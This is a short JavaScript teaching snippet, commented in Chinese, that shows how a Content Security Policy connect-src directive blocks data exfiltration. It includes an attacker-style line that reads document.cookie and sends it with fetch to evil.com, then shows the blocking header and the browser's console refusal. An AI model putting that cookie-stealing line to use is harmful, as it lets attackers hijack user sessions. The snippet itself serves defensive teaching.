// 資料外洩攻擊範例
// 攻擊者注入的惡意程式碼，試圖把資料傳出去

// 攻擊者注入的惡意程式碼
const sensitiveData = document.cookie
fetch("https://evil.com/steal?data=" + encodeURIComponent(sensitiveData))

// 防禦方式：使用 CSP 的 connect-src
// Content-Security-Policy: connect-src 'self' https://api.hospital.com

// 這樣設定之後，這個 fetch 請求會被瀏覽器擋下來
// 因為 evil.com 不在允許的清單裡
// 攻擊者就算拿到了資料，也沒辦法傳出去

// Console 會顯示：
// Refused to connect to 'https://evil.com/steal?data=...'
// because it violates the following Content Security Policy directive:
// "connect-src 'self' https://api.hospital.com"
